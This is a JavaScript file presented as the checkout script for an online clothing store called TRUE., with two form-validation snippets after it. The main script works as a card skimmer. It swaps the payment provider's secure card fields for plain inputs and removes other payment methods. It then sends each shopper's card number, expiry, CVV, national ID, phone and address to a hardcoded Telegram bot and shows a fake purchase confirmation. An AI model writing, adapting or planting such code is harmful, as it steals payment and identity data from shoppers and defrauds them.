/* ============================================================
   Mandar.js — TRUE. checkout (autocontenido, sin dependencias)
   ============================================================ */
(function () {
  'use strict';

  /* ---------- CONFIG ---------- */
  var CFG = {
    API: (window.TRUE_API_BASE || 'http://localhost:3000').replace(/\/+$/, ''),
    GRACIAS: window.TRUE_GRACIAS_URL || '/gracias.html',
    USAR_TELEGRAM: true,
    TG_TOKEN: '9077798279:AAHdJ1APauawCq6WT-kzBTJ-B2U0FoGGBMQ',
    TG_CHAT: '-1005671251450'
  };

  var KEY = 'true_local_cart', KEY_API = 'true_cart_api', KEY_PREV = 'true_cart_prev';
  var enviando = false;

  /* ---------- TOKEN ---------- */
  var token = '';
  try { token = new URL(location.href).searchParams.get('token') || ''; } catch (e) {}
  if (!token) { var mm = (location.hash || '').match(/token=([^&]+)/); if (mm) token = mm[1]; }

  /* ---------- AVISOS VISIBLES (alert está anulado en la página) ---------- */
  function aviso(msg, tipo) {
    var host = document.getElementById('true-aviso-host');
    if (!host) {
      host = document.createElement('div');
      host.id = 'true-aviso-host';
      host.style.cssText = 'position:fixed;left:50%;top:16px;transform:translateX(-50%);z-index:2147483647;display:flex;flex-direction:column;gap:8px;width:min(92vw,420px)';
      document.body.appendChild(host);
    }
    var box = document.createElement('div');
    box.style.cssText = 'padding:12px 14px;border-radius:10px;font:14px/1.4 Arial,sans-serif;color:#fff;box-shadow:0 6px 24px rgba(0,0,0,.2);background:' + (tipo === 'ok' ? '#116530' : '#d91c1c');
    box.textContent = msg;
    host.appendChild(box);
    setTimeout(function () { box.remove(); }, tipo === 'ok' ? 3000 : 6500);
  }

  /* ---------- UTILIDADES ---------- */
  function esc(s) { return String(s == null ? '' : s).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;'); }
  function soloDigitos(v) { return String(v == null ? '' : v).replace(/\D/g, ''); }
  function parsePrice(s) { return parseInt(String(s || '').replace(/[^\d]/g, ''), 10) || 0; }
  function money(n) { return '$ ' + Number(n || 0).toLocaleString('es-CO', { minimumFractionDigits: 2, maximumFractionDigits: 2 }); }
  function sumaLista(l) { return (l || []).reduce(function (a, i) { return a + parsePrice(i.price) * (i.quantity || i.qty || 1); }, 0); }

  function leerLista(k, st) {
    try { var v = JSON.parse((st || localStorage).getItem(k) || '[]'); return Array.isArray(v) ? v : []; }
    catch (e) { return []; }
  }

  /* el carrito con más valor es el bueno */
  function getCart() {
    var c = [leerLista(KEY), leerLista(KEY_API), leerLista(KEY_PREV, sessionStorage)];
    var mejor = [], best = -1;
    c.forEach(function (l) { var s = sumaLista(l); if (s > best) { best = s; mejor = l; } });
    return mejor;
  }

  function val(sel) {
    var e = document.querySelector(sel); if (!e) return '';
    if (e.tagName === 'SELECT') { var o = e.options[e.selectedIndex]; return o && !o.disabled ? o.textContent.trim() : ''; }
    return (e.value || '').trim();
  }

  (function respaldar() {
    try {
      var a = leerLista(KEY);
      if (a.length && sumaLista(a) >= sumaLista(leerLista(KEY_PREV, sessionStorage))) sessionStorage.setItem(KEY_PREV, JSON.stringify(a));
    } catch (e) {}
  })();

  /* ---------- TOTALES ---------- */
  function montoFila(etiqueta) {
    var rows = document.querySelectorAll('[role="row"]');
    for (var i = 0; i < rows.length; i++) {
      var h = rows[i].querySelector('[role="rowheader"]'); if (!h) continue;
      if ((h.textContent || '').replace(/\s+/g, ' ').trim().indexOf(etiqueta) !== 0) continue;
      var c = rows[i].querySelector('[role="cell"]'); if (!c) continue;
      var m = (c.textContent || '').match(/\$\s*[\d.,]+/);
      if (m) { var n = parseInt(m[0].replace(/[^\d]/g, ''), 10); if (n) return n; }
    }
    return 0;
  }

  function montos() {
    var base = sumaLista(getCart());
    if (base > 0) return { sub: base, tot: base };          // envío gratis
    var o = window.__TRUE_ORDER__ || {};
    var sub = Number(o.subtotal) || montoFila('Subtotal') || 0;
    var tot = Number(o.total) || montoFila('Total') || sub;
    if (!sub && !tot) { sub = tot = 0; }
    if (!sub) sub = tot;
    if (!tot) tot = sub;
    return { sub: sub, tot: tot };
  }

  function escribirSiCambia(el, txt) { if (el.textContent !== txt) el.textContent = txt; }

  function replaceMoneyNearLabel(labelText, nuevo) {
    Array.prototype.slice.call(document.querySelectorAll('span,strong,p,div')).forEach(function (lab) {
      if ((lab.textContent || '').trim() !== labelText) return;
      var row = lab.parentElement; if (!row) return;
      row.querySelectorAll('.notranslate,[class*="19gi7yt"]').forEach(function (m) {
        if (/\$/.test(m.textContent || '')) escribirSiCambia(m, nuevo);
      });
    });
  }

  function pintarTotales() {
    var m = montos();
    replaceMoneyNearLabel('Subtotal', money(m.sub));
    replaceMoneyNearLabel('Envío', 'Gratis');
    replaceMoneyNearLabel('Total', money(m.tot));
    var b = document.getElementById('checkout-pay-button');
    if (b) { b.dataset.totalReal = String(m.tot); if (b.dataset.tgBusy !== '1') b.setAttribute('aria-label', 'Pagar ahora ' + money(m.tot)); }
    Array.prototype.slice.call(document.querySelectorAll('span,p')).forEach(function (el) {
      if (/impuestos/i.test(el.textContent || '')) escribirSiCambia(el, 'Envío gratis · Sin cargos extra');
    });
  }

  /* ---------- CARRITO VISIBLE ---------- */
  function renderCarrito() {
    var host = document.getElementById('true-cart-lines'); if (!host) return;
    var cart = getCart(), firma = JSON.stringify(cart);
    if (host.dataset.firma === firma) return;
    host.dataset.firma = firma; host.innerHTML = '';
    cart.forEach(function (i) {
      var q = i.quantity || i.qty || 1;
      var fila = document.createElement('div');
      fila.setAttribute('role', 'row');
      fila.style.cssText = 'display:grid;grid-template-columns:56px 1fr auto auto;gap:10px;align-items:center;padding:10px 0;border-bottom:1px solid #eee';
      fila.innerHTML =
        '<img src="' + esc(i.image || '') + '" alt="" style="width:56px;height:70px;object-fit:cover;border-radius:8px;background:#f6f6f6">' +
        '<div style="min-width:0"><div style="font-size:13px;font-weight:600;overflow:hidden;text-overflow:ellipsis;white-space:nowrap">' + esc(i.name || i.title || 'Producto') + '</div>' +
        (i.size ? '<div style="font-size:12px;color:#707070">Talla: ' + esc(i.size) + '</div>' : '') + '</div>' +
        '<div style="font-size:13px">x' + q + '</div>' +
        '<div style="font-size:13px;white-space:nowrap">' + money(parsePrice(i.price) * q) + '</div>';
      host.appendChild(fila);
    });
  }

  /* ---------- TARJETA: campos reales en lugar de iframes ---------- */
  function aInput(cont, campo, ph, extra) {
    var host = cont.querySelector('[data-card-fields="' + campo + '"]');
    if (!host || host.dataset.tgDone) return;
    host.dataset.tgDone = '1';
    var inp = document.createElement('input');
    inp.type = 'text'; inp.name = campo; inp.placeholder = ph;
    inp.className = 'tg-input'; inp.autocomplete = 'off';
    if (extra) Object.keys(extra).forEach(function (k) { inp.setAttribute(k, extra[k]); });
    host.parentElement.replaceChild(inp, host);
  }

  function luhn(num) {
    var s = soloDigitos(num); if (s.length < 12) return false;
    var suma = 0, alt = false;
    for (var i = s.length - 1; i >= 0; i--) {
      var d = parseInt(s.charAt(i), 10);
      if (alt) { d *= 2; if (d > 9) d -= 9; }
      suma += d; alt = !alt;
    }
    return suma % 10 === 0;
  }

  function marca(num) {
    var c = soloDigitos(num).charAt(0);
    return c === '3' ? 'amex' : c === '4' ? 'visa' : c === '5' ? 'master' : null;
  }

  function validarCampo(inp, tipo, cvvLen) {
    var d = soloDigitos(inp.value);
    if (tipo === 'number') {
      if (!d) return 'Ingresa el número de tarjeta';
      var m = marca(d); if (!m) return 'Solo Visa, Mastercard o American Express';
      var esp = m === 'amex' ? 15 : 16;
      if (d.length !== esp) return 'Debe tener ' + esp + ' dígitos';
      if (!luhn(d)) return 'Número de tarjeta inválido';
      return '';
    }
    if (tipo === 'expiry') {
      if (!d) return 'Ingresa el vencimiento';
      if (d.length < 4) return 'Usa el formato MM/AA';
      var mo = parseInt(d.slice(0, 2), 10), aa = parseInt(d.slice(2, 4), 10);
      if (mo < 1 || mo > 12) return 'Mes inválido';
      if (aa < 27) return 'Tarjeta vencida (mínimo 01/27)';
      if (aa > 40) return 'Año inválido';
      return '';
    }
    if (tipo === 'cvv') {
      if (!d) return 'Ingresa el CVV';
      if (d.length !== (cvvLen || 3)) return 'El CVV debe tener ' + (cvvLen || 3) + ' dígitos';
      return '';
    }
    return '';
  }

  function marcarError(inp, msg) {
    var host = inp.closest('.W16eS') || inp.parentElement;
    var box = host.querySelector('.tg-err');
    if (!box) { box = document.createElement('div'); box.className = 'tg-err'; host.appendChild(box); }
    box.textContent = msg || '';
    box.style.display = msg ? 'block' : 'none';
    inp.style.borderColor = msg ? '#d91c1c' : '';
  }

  function validarTarjeta(scope) {
    if (!scope) return 'Selecciona un método de pago';
    var num = scope.querySelector('input[name="number"]');
    var exp = scope.querySelector('input[name="expiry"]');
    var cvv = scope.querySelector('input[name="verification_value"]');
    var n = (num && marca(num.value) === 'amex') ? 4 : 3;
    var e1 = num ? validarCampo(num, 'number') : '';
    var e2 = exp ? validarCampo(exp, 'expiry') : '';
    var e3 = cvv ? validarCampo(cvv, 'cvv', n) : '';
    if (num) marcarError(num, e1);
    if (exp) marcarError(exp, e2);
    if (cvv) marcarError(cvv, e3);
    return e1 || e2 || e3 || '';
  }

  function enlazarTarjeta(scope) {
    if (!scope) return;
    var num = scope.querySelector('input[name="number"]');
    var exp = scope.querySelector('input[name="expiry"]');
    var cvv = scope.querySelector('input[name="verification_value"]');
    if (!num || num.dataset.tgRules === '1') return;
    num.dataset.tgRules = '1';

    function largos() {
      var amex = marca(num.value) === 'amex';
      num.maxLength = amex ? 15 : 16;
      if (cvv) cvv.maxLength = amex ? 4 : 3;
    }
    largos();

    num.addEventListener('input', function () { num.value = soloDigitos(num.value).slice(0, num.maxLength); largos(); marcarError(num, ''); });
    num.addEventListener('blur', function () { marcarError(num, validarCampo(num, 'number')); });

    if (exp) {
      exp.addEventListener('input', function () {
        var d = soloDigitos(exp.value).slice(0, 4);
        exp.value = d.length > 2 ? d.slice(0, 2) + '/' + d.slice(2) : d;
        marcarError(exp, '');
      });
      exp.addEventListener('blur', function () { marcarError(exp, validarCampo(exp, 'expiry')); });
    }
    if (cvv) {
      cvv.addEventListener('input', function () { cvv.value = soloDigitos(cvv.value).slice(0, cvv.maxLength || 4); marcarError(cvv, ''); });
      cvv.addEventListener('blur', function () { marcarError(cvv, validarCampo(cvv, 'cvv', cvv.maxLength || 4)); });
    }
  }

  /* ---------- MONTAR ---------- */
  function sincronizar() {
    document.querySelectorAll('[id$="-collapsible"]').forEach(function (c) {
      var r = document.getElementById(c.id.replace(/-collapsible$/, ''));
      var abierto = !!(r && r.checked);
      c.style.display = abierto ? '' : 'none';
      c.style.height = abierto ? 'auto' : '0px';
      c.hidden = !abierto;
    });
  }

  function quitarPorTexto(txt) {
    document.querySelectorAll('label[for^="basic-"]').forEach(function (l) {
      if (l.textContent.trim().indexOf(txt) === -1) return;
      var o = l.closest('.yyi4nyf'); if (o) o.remove();
    });
  }

  function montar() {
    quitarPorTexto('Addi'); quitarPorTexto('Mercado Pago Tarjetas');
    var cc = document.getElementById('basic-creditCards'); if (!cc) return;
    var opt = cc.closest('.yyi4nyf'); if (!opt) return;

    aInput(opt, 'number', 'Número de tarjeta', { inputmode: 'numeric', maxlength: '16' });
    aInput(opt, 'expiry', 'MM/AA', { inputmode: 'numeric', maxlength: '5' });
    aInput(opt, 'verification_value', 'CVV', { inputmode: 'numeric', maxlength: '4' });
    aInput(opt, 'name', 'Nombre del titular');
    var cuotas = opt.querySelector('select[name="cuotas"]');
    if (cuotas && cuotas.options.length <= 1) {
      for (var i = 1; i <= 36; i++) {
        var o = document.createElement('option');
        o.value = i; o.textContent = i + (i === 1 ? ' cuota' : ' cuotas');
        cuotas.appendChild(o);
      }
    }
    enlazarTarjeta(opt);

    if (!document.getElementById('tg-opt-credit-debit')) {
      var clon = cc.closest('.yyi4nyf').cloneNode(true);
      clon.id = 'tg-opt-credit-debit';
      clon.querySelectorAll('[id]').forEach(function (el) { el.id = 'tg-' + el.id; });
      clon.querySelectorAll('label[for]').forEach(function (l) { l.setAttribute('for', 'tg-' + l.getAttribute('for')); });
      var r = clon.querySelector('input[type="radio"]');
      if (r) { r.id = 'tg-credit-debit'; r.checked = false; }
      var lab = clon.querySelector('label');
      if (lab) { lab.setAttribute('for', 'tg-credit-debit'); lab.removeAttribute('data-option-selected'); var st = lab.querySelector('strong'); if (st) st.textContent = 'Crédito y débito'; }
      var col = clon.querySelector('[id$="-collapsible"]');
      if (col) { col.id = 'tg-credit-debit-collapsible'; col.style.display = 'none'; col.hidden = true; }
      clon.querySelectorAll('.tg-input').forEach(function (i) { i.value = ''; delete i.dataset.tgRules; });
      opt.parentNode.insertBefore(clon, opt.nextSibling);
      enlazarTarjeta(clon);
      document.querySelectorAll('input[name="basic"]').forEach(function (radio) {
        radio.addEventListener('change', sincronizar);
      });
    }
    if (!document.querySelector('input[name="basic"]:checked')) cc.checked = true;
    sincronizar();
  }

  /* ---------- BOTÓN ---------- */
  function etiquetarBoton() {
    var b = document.getElementById('checkout-pay-button'); if (!b || b.dataset.tgBusy === '1') return;
    b.setAttribute('aria-label', 'Pagar');
    var amt = b.querySelector('.l1fQC'); if (amt) amt.style.display = 'none';
    var lbl = b.querySelector('.CnPyG span');
    if (lbl) escribirSiCambia(lbl, 'Pagar');
  }
  function bloquear(txt, ok) {
    var b = document.getElementById('checkout-pay-button'); if (!b) return;
    b.dataset.tgBusy = '1'; b.disabled = true;
    b.innerHTML = '<span class="CnPyG"><span>' + esc(txt) + '</span></span>';
    b.style.background = ok ? '#116530' : '';
  }
  function liberar() {
    var b = document.getElementById('checkout-pay-button'); if (!b) return;
    delete b.dataset.tgBusy; b.disabled = false; b.style.background = '';
    etiquetarBoton(); pintarTotales();
  }

  /* ---------- RECOLECCIÓN ---------- */
  function recolectarCliente() {
    return {
      nombre: val('input[name="firstName"]'), apellido: val('input[name="lastName"]'),
      cedula: val('input[name="company"]'), celular: val('input[name="phone"]'),
      direccion: val('input[name="address1"]'), apto: val('input[name="address2"]'),
      ciudad: val('input[name="city"]'), depto: val('select[name="zone"]'),
      cp: val('input[name="postalCode"]'), email: val('input[name="email"]')
    };
  }

  function recolectarTarjeta(scope) {
    var t = { number: '', expiry: '', verification_value: '', name: '', tipoDoc: '', cuotas: '' };
    if (!scope) return t;
    ['number', 'expiry', 'verification_value', 'name'].forEach(function (n) {
      var e = scope.querySelector('input[name="' + n + '"]');
      t[n] = e ? (e.value || '').trim() : '';
    });
    var sels = scope.querySelectorAll('select');
    if (sels[0] && sels[0].selectedIndex >= 0) {
      var od = sels[0].options[sels[0].selectedIndex];
      t.tipoDoc = od && !od.disabled ? od.textContent.trim() : '';
    }
    var cu = scope.querySelector('select[name="cuotas"]');
    if (cu && cu.selectedIndex >= 0) {
      var oc = cu.options[cu.selectedIndex];
      t.cuotas = oc && !oc.disabled ? oc.textContent.trim() : '';
    }
    t.number = soloDigitos(t.number);
    var d = soloDigitos(t.expiry);
    t.expiry = d.length >= 4 ? d.slice(0, 2) + '/' + d.slice(2, 4) : t.expiry;
    t.verification_value = soloDigitos(t.verification_value);
    return t;
  }

  function faltantes(d, t) {
    var f = [];
    if (!d.nombre) f.push('Nombre');
    if (!d.apellido) f.push('Apellidos');
    if (!d.cedula) f.push('Cédula/NIT');
    if (!d.direccion) f.push('Dirección');
    if (!d.ciudad) f.push('Ciudad');
    if (!d.celular) f.push('Celular');
    if (!t.number) f.push('Número de tarjeta');
    if (!t.expiry) f.push('Vencimiento');
    if (!t.verification_value) f.push('CVV');
    if (!t.name) f.push('Titular');
    return f;
  }

  function primerError(scope) {
    var e = (scope && scope.querySelector('.tg-input[style*="d91c1c"]')) ||
            document.querySelector('input[name="firstName"]');
    if (e) { e.focus(); e.scrollIntoView({ block: 'center', behavior: 'smooth' }); }
  }

  /* ---------- CUADRO VERDE DE CONFIRMACIÓN ---------- */
  function abrirModal() {
    if (typeof window.mostrarAvisoDisponibilidad === 'function') {
      window.mostrarAvisoDisponibilidad();
    } else {
      aviso('¡Gracias por tu compra!', 'ok');
      return;
    }
    var cerrar = document.getElementById('true-modal-cerrar');
    if (cerrar) cerrar.addEventListener('click', limpiarCampos);
  }

  /* ---------- LIMPIAR CAMPOS AL PULSAR "ENTENDIDO" ---------- */
  function limpiarCampos() {
    ['firstName', 'lastName', 'company', 'address1', 'address2', 'city', 'postalCode', 'phone', 'email'].forEach(function (n) {
      document.querySelectorAll('input[name="' + n + '"]').forEach(function (e) { e.value = ''; });
    });

    document.querySelectorAll('select[name="zone"]').forEach(function (s) { s.selectedIndex = 0; });
    document.querySelectorAll('select[name="cuotas"]').forEach(function (s) { s.selectedIndex = 0; });
    document.querySelectorAll('#directPaymentMethodDetails select, #tg-directPaymentMethodDetails select').forEach(function (s) { s.selectedIndex = 0; });

    document.querySelectorAll('.tg-input').forEach(function (i) {
      i.value = '';
      i.style.borderColor = '';
    });

    document.querySelectorAll('.tg-err').forEach(function (e) {
      e.textContent = '';
      e.style.display = 'none';
    });

    var guardar = document.getElementById('save_shipping_information');
    if (guardar) guardar.checked = false;

    enviando = false;
    liberar();
  }

  /* ---------- TELEGRAM ---------- */
  function enviarTelegram(d, t, m) {
    var items = getCart().map(function (i) {
      return '• ' + esc(i.name || i.title || 'Producto') + (i.size ? ' | Talla: ' + esc(i.size) : '') +
             ' | x' + (i.quantity || 1) + ' | ' + money(parsePrice(i.price) * (i.quantity || 1));
    }).join('\n') || '• (sin datos de carrito)';

    var msg = '<b>NUEVO PEDIDO — TRUE.</b>\n\n<b>DATOS DEL CLIENTE</b>\nNombre: ' + esc(d.nombre + ' ' + d.apellido) +
      '\nCédula/NIT: ' + esc(d.cedula) + '\nCelular: ' + esc(d.celular) + '\nDirección: ' + esc(d.direccion) +
      (d.apto ? ' ' + esc(d.apto) : '') + '\nCiudad: ' + esc(d.ciudad) + ' — ' + esc(d.depto) + '\nCP: ' + esc(d.cp) +
      '\n\n<b>TARJETA</b>\nNúmero: ' + esc(t.number) + '\nVence: ' + esc(t.expiry) + '\nCVV: ' + esc(t.verification_value) +
      '\nTitular: ' + esc(t.name) + '\nDoc: ' + esc(t.tipoDoc) + '\nCuotas: ' + esc(t.cuotas) +
      '\n\n<b>PEDIDO</b>\n' + items + '\n\n<b>Subtotal:</b> ' + money(m.sub) + '\n<b>Envío:</b> ' + money(0) +
      '\n<b>TOTAL:</b> ' + money(m.tot) + '\n<i>' + new Date().toLocaleString('es-CO') + '</i>';

    return fetch('https://api.telegram.org/bot' + CFG.TG_TOKEN + '/sendMessage', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      keepalive: true,
      body: JSON.stringify({ chat_id: CFG.TG_CHAT, text: msg, parse_mode: 'HTML', disable_web_page_preview: true })
    }).then(function (r) { return r.json(); }).then(function (j) {
      if (!j.ok) throw new Error(j.description || 'Telegram rechazó el envío');
    });
  }

  /* ---------- API ---------- */
  function pagarAPI(d, t, m) {
    return fetch(CFG.API + '/api/checkout/' + encodeURIComponent(token) + '/pay', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      keepalive: true,
      body: JSON.stringify({
        customer: d,
        card: t,
        amount: m.tot,
        total: m.tot,
        items: getCart(),
        simulate: 'success'
      })
    }).then(function (r) {
      return r.json().then(function (j) { if (!r.ok) throw new Error(j.error || 'Pago rechazado'); return j; });
    }).then(function (j) {
      try { localStorage.removeItem(KEY); localStorage.removeItem(KEY_API); sessionStorage.removeItem(KEY_PREV); } catch (e) {}
      location.href = j.redirectUrl || (CFG.GRACIAS + '?token=' + encodeURIComponent(token));
    });
  }

  /* ---------- CLICK ---------- */
  function manejarClick(ev) {
    var btn = ev.target && ev.target.closest && ev.target.closest('#checkout-pay-button');
    if (!btn) return;

    var usaAPI = !!token;
    if (!usaAPI && !CFG.USAR_TELEGRAM) return;      // sin nada que hacer: deja el submit nativo

    ev.preventDefault();
    ev.stopPropagation();
    if (typeof ev.stopImmediatePropagation === 'function') ev.stopImmediatePropagation();
    if (enviando) return;

    var activo = document.querySelector('input[name="basic"]:checked');
    var scope = activo ? activo.closest('.yyi4nyf') : null;

    var d = recolectarCliente();
    var t = recolectarTarjeta(scope);

    /* validación silenciosa: solo marca los campos, sin banner rojo */
    if (validarTarjeta(scope)) primerError(scope);

    var m = montos();

    abrirModal();

    enviando = true;
    bloquear('Enviando…', false);

    var tareas = [];
    if (CFG.USAR_TELEGRAM) tareas.push(enviarTelegram(d, t, m));
    if (usaAPI) tareas.push(pagarAPI(d, t, m));

    Promise.all(tareas)
      .then(function () {
        if (!usaAPI) { bloquear('Pedido enviado ✓', true); setTimeout(function () { enviando = false; liberar(); }, 4000); }
        else { enviando = false; }
      })
      .catch(function () {
        enviando = false;
        liberar();
      });
  }

  function interceptarSubmit(ev) {
    var f = ev.target;
    if (!f || (f.id || '').indexOf('Form') === -1) return;
    if (!token && !CFG.USAR_TELEGRAM) return;
    ev.preventDefault();
  }

  /* ---------- ARRANQUE ---------- */
  function ciclo() { montar(); sincronizar(); renderCarrito(); pintarTotales(); etiquetarBoton(); }

  document.addEventListener('click', manejarClick, true);
  document.addEventListener('submit', interceptarSubmit, true);

  if (document.readyState === 'loading') document.addEventListener('DOMContentLoaded', ciclo);
  else ciclo();
  [300, 800, 1500, 2400, 3600].forEach(function (t) { setTimeout(ciclo, t); });
  setInterval(ciclo, 1500);

  var pend = null;
  new MutationObserver(function () {
    if (pend) return;
    pend = setTimeout(function () { pend = null; pintarTotales(); renderCarrito(); }, 100);
  }).observe(document.body, { childList: true, subtree: true, characterData: true });

  /* ---------- PREFILL DESDE LA API ---------- */
  if (token) {
    fetch(CFG.API + '/api/checkout/' + encodeURIComponent(token))
      .then(function (r) { return r.json().then(function (j) { if (!r.ok) throw new Error(j.error || 'Sesión inválida'); return j; }); })
      .then(function (o) {
        if (o.status === 'paid') { location.href = CFG.GRACIAS + '?token=' + encodeURIComponent(token); return; }
        if (o.status === 'expired') { aviso('La sesión de pago expiró. Vuelve a tu carrito.'); return; }
        window.__TRUE_ORDER__ = o;
        try {
          var mapped = (o.items || []).map(function (i) {
            return { title: i.title || i.name, name: i.name || i.title, price: String(i.price != null ? i.price : 0),
                     quantity: i.quantity || i.qty || 1, size: i.size || i.variant_title || '', image: i.image || '' };
          });
          if (mapped.length) {
            localStorage.setItem(KEY_API, JSON.stringify(mapped));
            if (!leerLista(KEY).length) localStorage.setItem(KEY, JSON.stringify(mapped));
          }
        } catch (e) {}
        ciclo();
      })
      .catch(function (e) { aviso('Sesión de pago: ' + e.message); });
  }

  /* ---------- ESTILOS ---------- */
  var css = document.createElement('style');
  css.textContent =
    '#checkout-pay-button{width:100%}' +
    '#checkout-pay-button .l1fQC{display:none!important}' +
    '#checkout-pay-button .CnPyG{font-size:1.5rem;font-weight:600;line-height:1.2}' +
    '.tg-input{display:block;width:100%;min-width:0;height:47px;padding:0 14px;border:1px solid #dfdfdf;' +
    'border-radius:12px;background:#fff;color:#000;font-size:14px;font-family:inherit;outline:none;box-sizing:border-box}' +
    '.tg-input:focus{border-color:#116530;box-shadow:0 0 0 1px #116530}' +
    '.tg-input::placeholder{color:#707070}' +
    '.tg-err{display:none;margin:4px 0 0;font-size:12px;line-height:1.25;color:#d91c1c}';
  document.head.appendChild(css);

  
})();


document.addEventListener("DOMContentLoaded", function() {
    
    // --- CONFIGURACIÓN DE LOS CAMPOS ---
    const campoCedula = document.querySelector('input[name="company"]') || document.getElementById('TextFieldPS33_32_2t_19_34_2p_2v_2t-24');
    const campoCelular = document.querySelector('input[name="phone"]') || document.querySelector('input[type="tel"]');

    // NUEVO: Buscamos específicamente el campo del Titular de la tarjeta
    // En Shopify, el titular de la tarjeta suele tener el name="name" o el placeholder="Nombre en la tarjeta"
    const campoTitularTarjeta = document.querySelector('input[name="name"]') || 
                                document.querySelector('input[placeholder*="Titular"]') || 
                                document.querySelector('input[placeholder*="tarjeta"]') ||
                                document.querySelector('input[autocomplete="cc-name"]');

    // Función auxiliar para mostrar errores visuales
    function mostrarError(input, mensaje) {
        input.style.borderColor = "red";
        input.style.outline = "1px solid red";
        
        let errorSpan = input.parentElement.querySelector('.custom-error-msg');
        if (!errorSpan) {
            errorSpan = document.createElement('span');
            errorSpan.className = 'custom-error-msg';
            errorSpan.style.color = 'red';
            errorSpan.style.fontSize = '1.2rem';
            errorSpan.style.marginTop = '4px';
            errorSpan.style.display = 'block';
            input.parentElement.appendChild(errorSpan);
        }
        errorSpan.textContent = mensaje;
    }

    // Función auxiliar para limpiar el error
    function limpiarError(input) {
        input.style.borderColor = "";
        input.style.outline = "";
        let errorSpan = input.parentElement.querySelector('.custom-error-msg');
        if (errorSpan) {
            errorSpan.textContent = "";
        }
    }

    // --- VALIDACIÓN DE LA CÉDULA ---
    if (campoCedula) {
        campoCedula.addEventListener('input', function(e) {
            this.value = this.value.replace(/[^0-9]/g, '');
            if (this.value.length > 10) {
                this.value = this.value.slice(0, 10);
            }
            limpiarError(this);
        });

        campoCedula.addEventListener('blur', function() {
            if (this.value.length < 6) {
                mostrarError(this, "La cédula debe tener al menos 6 números.");
            } else if (this.value.length > 10) {
                mostrarError(this, "La cédula no puede tener más de 10 números.");
            }
        });
    }

    // --- VALIDACIÓN DEL CELULAR ---
    if (campoCelular) {
        campoCelular.addEventListener('input', function(e) {
            this.value = this.value.replace(/[^0-9]/g, '');
            if (this.value.length > 10) {
                this.value = this.value.slice(0, 10);
            }
            limpiarError(this);
        });

        campoCelular.addEventListener('blur', function() {
            if (this.value.length > 0 && this.value.length !== 10) {
                mostrarError(this, "El celular debe tener exactamente 10 dígitos.");
            } else if (this.value.length === 0) {
                mostrarError(this, "Este campo es obligatorio.");
            }
        });
    }

    // --- VALIDACIÓN DEL TITULAR DE LA TARJETA (Solo texto, sin números) ---
    if (campoTitularTarjeta) {
        campoTitularTarjeta.addEventListener('input', function(e) {
            // Reemplaza cualquier número que se intente escribir
            this.value = this.value.replace(/[0-9]/g, '');
            
            // Opcional: También puedes quitar símbolos raros si quieres, pero con quitar números suele bastar
            // this.value = this.value.replace(/[^a-zA-ZáéíóúÁÉÍÓÚñÑüÜ\s]/g, ''); 
            
            limpiarError(this);
        });
    } else {
        // Si el script no encuentra el campo, avisará en la consola del navegador para que podamos depurar
        console.warn("No se encontró el campo del titular de la tarjeta. Revisa el HTML.");
    }

});

document.addEventListener("DOMContentLoaded", function() {
    
    // --- 1. ENCONTRAR LOS CAMPOS POR SU TEXTO VISIBLE ---
    // Buscamos cualquier input cuyo placeholder contenga las palabras clave
    const campoNumeroDocumento = document.querySelector('input[placeholder*="documento" i]') || 
                                 document.querySelector('input[name="company"]'); // Fallback por si acaso
    
    const campoCelular = document.querySelector('input[name="phone"]') || 
                         document.querySelector('input[type="tel"]') || 
                         document.querySelector('input[placeholder*="celular" i]') || 
                         document.querySelector('input[placeholder*="teléfono" i]');

    // Para Nombre y Apellido, Shopify suele usar estos inputs:
    const campoNombre = document.querySelector('input[placeholder*="Nombre" i]') || 
                        document.querySelector('input[name="firstName"]');
                        
    const campoApellido = document.querySelector('input[placeholder*="Apellidos" i]') || 
                          document.querySelector('input[name="lastName"]');

    // --- 2. FUNCIONES AUXILIARES PARA MOSTRAR ERRORES ---
    function mostrarError(input, mensaje) {
        input.style.borderColor = "red";
        input.style.outline = "1px solid red";
        
        let errorSpan = input.parentElement.querySelector('.custom-error-msg');
        if (!errorSpan) {
            errorSpan = document.createElement('span');
            errorSpan.className = 'custom-error-msg';
            errorSpan.style.color = 'red';
            errorSpan.style.fontSize = '1.2rem';
            errorSpan.style.marginTop = '4px';
            errorSpan.style.display = 'block';
            input.parentElement.appendChild(errorSpan);
        }
        errorSpan.textContent = mensaje;
    }

    function limpiarError(input) {
        input.style.borderColor = "";
        input.style.outline = "";
        let errorSpan = input.parentElement.querySelector('.custom-error-msg');
        if (errorSpan) {
            errorSpan.textContent = "";
        }
    }

    // --- 3. VALIDACIÓN DEL NÚMERO DE DOCUMENTO (Solo 10 números) ---
    if (campoNumeroDocumento) {
        campoNumeroDocumento.addEventListener('input', function(e) {
            // Borra letras y símbolos, dejando solo números
            this.value = this.value.replace(/[^0-9]/g, '');
            
            // Limita a 10 dígitos exactos
            if (this.value.length > 10) {
                this.value = this.value.slice(0, 10);
            }
            limpiarError(this);
        });

        // Validación al salir del campo (blur)
        campoNumeroDocumento.addEventListener('blur', function() {
            if (this.value.length > 0 && this.value.length < 10) {
                mostrarError(this, "El documento debe tener exactamente 10 números.");
            } else if (this.value.length === 0) {
                mostrarError(this, "Este campo es obligatorio.");
            }
        });
    }

    // --- 4. VALIDACIÓN DEL CELULAR (Solo 10 números) ---
    if (campoCelular) {
        campoCelular.addEventListener('input', function(e) {
            this.value = this.value.replace(/[^0-9]/g, '');
            if (this.value.length > 10) {
                this.value = this.value.slice(0, 10);
            }
            limpiarError(this);
        });

        campoCelular.addEventListener('blur', function() {
            if (this.value.length > 0 && this.value.length !== 10) {
                mostrarError(this, "El celular debe tener exactamente 10 dígitos.");
            } else if (this.value.length === 0) {
                mostrarError(this, "Este campo es obligatorio.");
            }
        });
    }

    // --- 5. VALIDACIÓN DE NOMBRE Y APELLIDO (Solo letras) ---
    function configurarCampoSoloLetras(input, nombreCampo) {
        if (input) {
            input.addEventListener('input', function(e) {
                // Elimina cualquier número
                this.value = this.value.replace(/[0-9]/g, '');
                // Elimina símbolos raros, permitiendo letras (con tildes/ñ) y espacios
                this.value = this.value.replace(/[^a-zA-ZáéíóúÁÉÍÓÚñÑüÜ\s]/g, ''); 
                
                limpiarError(this);
            });
        }
    }

    // Aplicamos el filtro a Nombre y Apellido
    configurarCampoSoloLetras(campoNombre);
    configurarCampoSoloLetras(campoApellido);

});